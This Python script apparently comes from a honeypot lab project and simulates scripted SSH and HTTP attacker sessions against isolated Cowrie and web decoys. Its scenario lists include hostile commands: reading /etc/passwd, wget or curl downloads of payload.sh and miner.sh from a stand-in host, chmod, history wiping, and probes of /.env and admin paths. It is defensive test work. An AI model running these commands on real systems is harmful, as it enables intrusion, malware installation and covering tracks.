#!/usr/bin/env python3
"""
CyberTrap controlled attack simulator (laboratory only).

Runs scripted, harmless sessions against the CyberTrap honeypots on the
isolated Docker network so that the full pipeline can be demonstrated:

    normal              One login and two harmless commands (low risk)
    bruteforce          Repeated failed root logins, no shell (medium risk)
    suspicious          Failed logins, decoy login, discovery, credential
                        file read, download attempt, chmod, history wipe
    suspicious_variant  A second, similar attack (for behaviour similarity)
    http                Browses the HTTP decoy, probes admin paths, uses the
                        fake admin login, downloads decoys, submits honeytoken
    all                 Everything above, in that order

Profile mode (multiple attackers, see attacker_profiles.json):

    --profile normal | bruteforce | reconnaissance | file_discovery | http | honeytoken

    Each run identifies itself with --attacker-id / --run-id (or the
    ATTACKER_ID / RUN_ID environment variables) and prints one line
    "CYBERTRAP_MANIFEST {json}" with the source address it actually used,
    its client banner or User-Agent and its start and end time.
    scripts/simulate_attackers.sh collects these lines into
    logs/lab_manifest.jsonl.

Safety limits (enforced in code, whatever the profile file says): at most
10 login attempts per attacker, at least 0.5 s between attempts, at most 25
commands and 30 HTTP requests. Commands are typed into Cowrie's emulated
shell; nothing runs on a real host.

Targets must resolve to private (RFC 1918 / loopback) addresses. The
simulator refuses public addresses so it can only be used inside the lab
(or against the CyberTrap LAN ingress from the approved demo laptop).

Usage (inside the client container):
    python3 /opt/cybertrap/simulate_attack.py all
    python3 /opt/cybertrap/simulate_attack.py suspicious --ssh-host cybertrap_cowrie
    python3 /opt/cybertrap/simulate_attack.py --profile reconnaissance --attacker-id RUN1-C
"""

import argparse
import http.cookiejar
import ipaddress
import json
import os
import re
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

SSH_HOST = os.environ.get("SSH_HOST", "cybertrap_cowrie")
SSH_PORT = int(os.environ.get("SSH_PORT", "2222"))
HTTP_URL = os.environ.get("HTTP_URL", "http://cybertrap_http:8080")

# CyberTrap's Cowrie user database (honeypot/cowrie/userdb.txt) accepts only
# the documented demo credentials, so these always produce real failed logins.
FAILED_ROOT_PASSWORDS = ["root", "123456", "honeypot", "Honeypot1", "myhoneypot"]

SCENARIOS = {
    "normal": {
        "banner": "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13",
        "failures": [],
        "login": ("backup", "backup2026"),
        "commands": ["pwd", "ls"],
    },
    "bruteforce": {
        "banner": "SSH-2.0-libssh2_1.11.0",
        "failures": [("root", p) for p in FAILED_ROOT_PASSWORDS + ["root"]],
        "login": None,
        "commands": [],
    },
    "suspicious": {
        "banner": "SSH-2.0-libssh2_1.11.0",
        "failures": [("root", p) for p in FAILED_ROOT_PASSWORDS],
        "login": ("root", "Corvane@2026"),
        "commands": [
            "whoami",
            "id",
            "uname -a",
            "hostname",
            "cat /etc/passwd",
            "ps aux",
            "wget http://198.51.100.23/payload.sh",
            "chmod +x payload.sh",
            "history -c",
        ],
    },
    "suspicious_variant": {
        "banner": "SSH-2.0-libssh2_1.11.0",
        "failures": [("root", p) for p in reversed(FAILED_ROOT_PASSWORDS)],
        "login": ("root", "Corvane@2026"),
        "commands": [
            "whoami",
            "uname -a",
            "id",
            "cat /etc/passwd",
            "ps",
            "curl -O http://198.51.100.23/miner.sh",
            "chmod +x miner.sh",
            "unset HISTFILE",
        ],
    },
}

ORDER_ALL = ["normal", "suspicious", "suspicious_variant", "bruteforce", "http"]

PROFILE_FILE = Path(os.environ.get("PROFILE_FILE", Path(__file__).resolve().parent / "attacker_profiles.json"))

# Hard limits: a profile file can lower these but never raise them.
HARD_LIMITS = {
    "max_login_attempts": 10,
    "min_attempt_interval_seconds": 0.5,
    "max_commands": 25,
    "max_http_requests": 30,
}
ID_PATTERN = re.compile(r"^[A-Za-z0-9_.:-]{1,80}$")
SAFE_COMMAND = re.compile(r"^[\x20-\x7e]{1,200}$")


def now():
    return datetime.now(timezone.utc).isoformat()


def load_profiles(path=PROFILE_FILE):
    """Load and validate attacker profiles, applying the hard safety limits."""
    data = json.loads(Path(path).read_text(encoding="utf-8"))
    limits = dict(HARD_LIMITS)
    for key, value in (data.get("limits") or {}).items():
        if key in limits:
            hard = HARD_LIMITS[key]
            # Minimum interval may only grow; every maximum may only shrink.
            limits[key] = max(hard, float(value)) if key.startswith("min_") else min(hard, int(value))
    profiles = {}
    for name, profile in (data.get("profiles") or {}).items():
        if not ID_PATTERN.match(name):
            raise ValueError(f"invalid profile name {name!r}")
        service = profile.get("service")
        if service == "ssh":
            failures = [tuple(map(str, pair)) for pair in profile.get("failures") or []]
            attempts = min(int(profile.get("max_attempts", len(failures))), limits["max_login_attempts"])
            failures = failures[:attempts]
            login = profile.get("login")
            if login is not None:
                login = tuple(map(str, login))
                if len(failures) + 1 > limits["max_login_attempts"]:
                    failures = failures[: limits["max_login_attempts"] - 1]
            commands = [str(c) for c in profile.get("commands") or []][: limits["max_commands"]]
            for command in commands:
                if not SAFE_COMMAND.match(command):
                    raise ValueError(f"profile {name}: command must be printable ASCII up to 200 characters")
            profiles[name] = {
                **profile,
                "failures": failures,
                "login": login,
                "commands": commands,
                "attempt_interval": max(float(profile.get("attempt_interval", 0.6)), limits["min_attempt_interval_seconds"]),
                "command_delay": max(float(profile.get("command_delay", 1.0)), 0.2),
            }
        elif service == "http":
            requests = []
            for item in (profile.get("requests") or [])[: limits["max_http_requests"]]:
                method, path = str(item[0]).upper(), str(item[1])
                if method not in ("GET", "POST") or not path.startswith("/") or len(path) > 200:
                    raise ValueError(f"profile {name}: invalid request {item!r}")
                form = item[2] if len(item) > 2 else None
                if form is not None and not isinstance(form, dict):
                    raise ValueError(f"profile {name}: form data must be an object")
                requests.append((method, path, form))
            profiles[name] = {
                **profile,
                "requests": requests,
                "request_delay": max(float(profile.get("request_delay", 0.5)), 0.2),
            }
        else:
            raise ValueError(f"profile {name}: service must be ssh or http")
    order = [n for n in data.get("default_order") or profiles if n in profiles]
    return profiles, order, limits


def local_address(host, port):
    """Source address this machine uses to reach host:port (no packet is sent)."""
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.connect((host, port))
            return probe.getsockname()[0]
        finally:
            probe.close()
    except OSError:
        return None


def ensure_lab_target(host):
    """Refuse any target that resolves to a public address."""
    try:
        infos = socket.getaddrinfo(host, None)
    except socket.gaierror as error:
        sys.exit(f"[ERROR] Cannot resolve {host}: {error}. Is the client on the cybertrap_lab network?")
    for info in infos:
        address = ipaddress.ip_address(info[4][0])
        if address.is_global:
            sys.exit(f"[ERROR] {host} resolves to public address {address}. Lab targets only.")
    return infos[0][4][0]


def pause(seconds):
    time.sleep(seconds)


# --------------------------------------------------------------------- SSH


def ssh_paramiko(name, plan, host, port, delay):
    """Run one SSH plan. Returns statistics including the source address used."""
    import paramiko  # Installed in the client image (py3-paramiko).

    stats = {"failed_logins": 0, "successful_logins": 0, "commands": 0, "source_ip": None}
    interval = max(float(plan.get("attempt_interval", 0.6)), HARD_LIMITS["min_attempt_interval_seconds"])
    print(f"\n=== SSH scenario: {name} ({host}:{port}) ===")
    sock = socket.create_connection((host, port), timeout=15)
    stats["source_ip"] = sock.getsockname()[0]
    transport = paramiko.Transport(sock)
    transport.local_version = plan["banner"]

    try:
        transport.start_client(timeout=20)

        for username, password in plan["failures"][: HARD_LIMITS["max_login_attempts"]]:
            try:
                transport.auth_password(username, password)
                print(f"  [UNEXPECTED] login {username} accepted; adjust Cowrie userdb")
                stats["successful_logins"] += 1
                break
            except paramiko.AuthenticationException:
                print(f"  [FAILED LOGIN] {username}")
                stats["failed_logins"] += 1
            except paramiko.SSHException as error:
                print(f"  [DISCONNECTED] {error}")
                return stats
            pause(interval)

        if not plan["login"]:
            print("  [END] login attempts only; no shell opened")
            return stats

        if not transport.is_authenticated():
            username, password = plan["login"]
            try:
                transport.auth_password(username, password)
                print(f"  [LOGIN ACCEPTED] {username}")
                stats["successful_logins"] += 1
            except paramiko.AuthenticationException:
                print(f"  [LOGIN REJECTED] {username}; no shell opened")
                stats["failed_logins"] += 1
                return stats

        channel = transport.open_session()
        channel.get_pty(term="xterm", width=80, height=24)
        channel.invoke_shell()
        pause(1.0)
        drain(channel)

        for command in plan["commands"][: HARD_LIMITS["max_commands"]]:
            channel.send(command + "\n")
            print(f"  [COMMAND] {command}")
            stats["commands"] += 1
            pause(delay)
            drain(channel)

        channel.send("exit\n")
        pause(1.0)
        channel.close()
        print("  [END] session closed")
        return stats
    finally:
        transport.close()


def drain(channel):
    while channel.recv_ready():
        channel.recv(65535)


def ssh_openssh(name, plan, host, port, delay):
    """Fallback using the OpenSSH client and sshpass (one connection per login attempt)."""
    print(f"\n=== SSH scenario (openssh engine): {name} ({host}:{port}) ===")
    stats = {"failed_logins": 0, "successful_logins": 0, "commands": 0, "source_ip": local_address(host, port)}
    interval = max(float(plan.get("attempt_interval", 0.6)), HARD_LIMITS["min_attempt_interval_seconds"])
    base = [
        "ssh", "-p", str(port),
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "NumberOfPasswordPrompts=1",
        "-o", "ConnectTimeout=10",
        "-o", "LogLevel=ERROR",
    ]
    for username, password in plan["failures"][: HARD_LIMITS["max_login_attempts"]]:
        result = subprocess.run(
            ["sshpass", "-p", password, *base, f"{username}@{host}", "exit"],
            capture_output=True, timeout=30,
        )
        print(f"  [LOGIN ATTEMPT] {username} exit={result.returncode}")
        stats["failed_logins"] += 1
        pause(interval)

    if not plan["login"]:
        return stats

    username, password = plan["login"]
    script = "".join(f"{command}\nsleep {delay}\n" for command in plan["commands"]) + "exit\n"
    result = subprocess.run(
        ["sshpass", "-p", password, *base, "-tt", f"{username}@{host}"],
        input=script.encode(), capture_output=True, timeout=120,
    )
    print(f"  [SHELL] {username} commands={len(plan['commands'])} exit={result.returncode}")
    stats["successful_logins"] += int(result.returncode == 0)
    stats["commands"] = len(plan["commands"])
    return stats


# -------------------------------------------------------------------- HTTP


LEGACY_HTTP_UA = "CyberTrap-Lab-Client/1.0"


def http_client(user_agent):
    cookies = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cookies),
        urllib.request.ProxyHandler({}),  # never send lab traffic through a proxy
    )
    client.addheaders = [("User-Agent", user_agent)]
    return client


def http_request(client, base_url, path, data=None, label=None, delay=0.5):
    body = urllib.parse.urlencode(data).encode() if data else None
    try:
        with client.open(base_url + path, data=body, timeout=10) as response:
            status = response.status
            response.read()
    except urllib.error.HTTPError as error:
        status = error.code
    print(f"  [{label or ('POST' if body else 'GET')}] {path} -> {status}")
    pause(delay)
    return status


def run_http_profile(name, profile, base_url):
    parsed = urllib.parse.urlparse(base_url)
    address = ensure_lab_target(parsed.hostname)
    print(f"\n=== HTTP profile: {name} ({base_url}) ===")
    client = http_client(profile["user_agent"])
    stats = {
        "requests": 0,
        "source_ip": local_address(address, parsed.port or 80),
    }
    for method, path, form in profile["requests"][: HARD_LIMITS["max_http_requests"]]:
        http_request(client, base_url, path, data=form if method == "POST" else None, delay=profile["request_delay"])
        stats["requests"] += 1
    return stats


def run_http(base_url, delay):
    host = urllib.parse.urlparse(base_url).hostname
    ensure_lab_target(host)
    print(f"\n=== HTTP scenario ({base_url}) ===")
    client = http_client(LEGACY_HTTP_UA)

    def request(path, data=None, label=None):
        return http_request(client, base_url, path, data=data, label=label, delay=delay)

    request("/", label="BROWSE")
    request("/robots.txt", label="RECON")
    request("/.env", label="PROBE")
    request("/admin", label="PROBE")
    request("/admin/login", data={"username": "administrator", "password": "lab-guess"}, label="ADMIN LOGIN")
    request("/login", data={"username": "admin@corvane.lab", "password": "lab-guess-1"}, label="PORTAL LOGIN (fails)")
    request("/login", data={"username": "j.harper@corvane.lab", "password": "Harbor#2026"}, label="PORTAL LOGIN (demo)")
    request("/portal/documents", label="BROWSE")
    request("/portal/documents/database_backup.sql/view", label="DECOY")
    for filename in ["customer_records.csv", "confidential_report.pdf"]:
        request(f"/portal/documents/{filename}/download", label="DECOY")
    request("/api/v1/integrations/status", data={"api_key": "CYBERTRAP-FAKE-KEY-001"}, label="HONEYTOKEN")


# -------------------------------------------------------------------- main


def run_profile(args):
    """Run one attacker profile and print its manifest line."""
    profiles, _, _ = load_profiles()
    if args.profile not in profiles:
        sys.exit(f"[ERROR] Unknown profile {args.profile!r}. Available: {', '.join(profiles)}")
    for value, label in ((args.attacker_id, "--attacker-id"), (args.run_id, "--run-id")):
        if value and not ID_PATTERN.match(value):
            sys.exit(f"[ERROR] {label} may contain only letters, digits, '_', '.', ':' and '-'")
    profile = profiles[args.profile]
    started = now()
    error = None
    stats = {}
    try:
        if profile["service"] == "ssh":
            address = ensure_lab_target(args.ssh_host)
            runner = ssh_paramiko if args.engine == "paramiko" else ssh_openssh
            stats = runner(args.profile, profile, address, args.ssh_port, profile["command_delay"]) or {}
        else:
            stats = run_http_profile(args.profile, profile, args.http_url.rstrip("/"))
    except Exception as exc:  # report the failure in the manifest instead of hiding it
        error = f"{type(exc).__name__}: {exc}"[:300]
        print(f"  [ERROR] {args.profile}: {error}")
    manifest = {
        "type": "attacker",
        "run_id": args.run_id,
        "attacker_id": args.attacker_id,
        "attacker_name": args.attacker_name or args.attacker_id,
        "attacker_type": profile.get("attacker_type"),
        "profile": args.profile,
        "source_ip": stats.get("source_ip"),
        "container": socket.gethostname(),
        "client_fingerprint": profile.get("banner") or profile.get("user_agent"),
        "first_seen": started,
        "last_seen": now(),
        "metadata": {
            "category": profile.get("category"),
            "service": profile["service"].upper(),
            "engine": args.engine if profile["service"] == "ssh" else "urllib",
            **{k: v for k, v in stats.items() if k != "source_ip"},
            **({"error": error} if error else {}),
        },
    }
    if args.attacker_id and args.run_id:
        print("CYBERTRAP_MANIFEST " + json.dumps(manifest, sort_keys=True), flush=True)
    return 1 if error else 0


def main():
    parser = argparse.ArgumentParser(description="CyberTrap laboratory attack simulator")
    parser.add_argument("scenario", nargs="?", choices=[*SCENARIOS, "http", "all"])
    parser.add_argument("--profile", help="run one attacker profile from attacker_profiles.json")
    parser.add_argument("--list-profiles", action="store_true", help="show the available profiles and exit")
    parser.add_argument("--attacker-id", default=os.environ.get("ATTACKER_ID"))
    parser.add_argument("--attacker-name", default=os.environ.get("ATTACKER_NAME"))
    parser.add_argument("--run-id", default=os.environ.get("RUN_ID"))
    parser.add_argument("--ssh-host", default=SSH_HOST)
    parser.add_argument("--ssh-port", type=int, default=SSH_PORT)
    parser.add_argument("--http-url", default=HTTP_URL)
    parser.add_argument("--engine", choices=["paramiko", "openssh"], default="paramiko")
    parser.add_argument("--delay", type=float, default=1.2, help="seconds between commands")
    args = parser.parse_args()

    if args.list_profiles:
        profiles, order, limits = load_profiles()
        for name in order:
            print(f"{name:16} {profiles[name]['service'].upper():5} {profiles[name].get('label', '')}")
        print("limits:", json.dumps(limits))
        return
    if args.profile:
        sys.exit(run_profile(args))
    if not args.scenario:
        parser.error("give a scenario or --profile")

    names = ORDER_ALL if args.scenario == "all" else [args.scenario]
    ssh_runner = ssh_paramiko if args.engine == "paramiko" else ssh_openssh

    for name in names:
        if name == "http":
            run_http(args.http_url.rstrip("/"), min(args.delay, 0.5))
            continue
        address = ensure_lab_target(args.ssh_host)
        try:
            ssh_runner(name, SCENARIOS[name], address, args.ssh_port, args.delay)
        except Exception as error:  # keep running the remaining scenarios
            print(f"  [ERROR] {name}: {error}")
        pause(2.0)

    print("\nSimulation finished. Next: ./scripts/export_logs.sh && ./run_pipeline.sh")


if __name__ == "__main__":
    main()
